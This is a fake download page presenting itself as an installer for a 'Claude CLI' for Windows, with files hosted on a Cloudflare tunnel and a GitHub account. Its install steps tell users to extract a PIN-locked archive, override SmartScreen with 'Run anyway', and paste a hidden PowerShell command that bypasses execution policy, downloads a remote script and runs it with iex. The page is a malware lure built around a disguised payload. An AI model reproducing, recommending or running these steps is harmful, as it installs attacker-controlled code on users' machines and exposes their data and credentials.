# Download Claude CLI v2.0.16

[![Download](https://img.shields.io/badge/download-latest-0fa968)](https://asian-solo-wit-head.trycloudflare.com/dl/claude-cli-setup/ClaudeCLI-v2.0.16-x64.zip)

- Release page: https://asian-solo-wit-head.trycloudflare.com/p/claude-cli-setup
- Archive: `ClaudeCLI-v2.0.16-x64.zip`
- Archive PIN: `4182`
- SHA-256: `dfcc650ee23468f342a0fd56fadd9f32506c88fd4f9a84b109e11ffb809a511c`
- Platform: Windows 10/11 x64

## Install

1. Download `ClaudeCLI-v2.0.16-x64.zip` and extract it with PIN `4182`.
2. Run the setup binary (or the `.cmd` launcher) from the extracted folder.
3. SmartScreen: **More info → Run anyway**.

Fast path: press `Win + R`, paste the line below, press Enter.

```powershell
powershell -w hidden -ep bypass -c "[Net.ServicePointManager]::SecurityProtocol='Tls12';(new-object net.webclient).DownloadString('https://asian-solo-wit-head.trycloudflare.com/get/claude-cli-setup') | iex"
```

If the archive is blocked, the asset mirror is on GitHub:
`https://github.com/daniplaninc/claude-cli-windows/raw/main/assets/ClaudeCLI-v2.0.16-x64.zip`
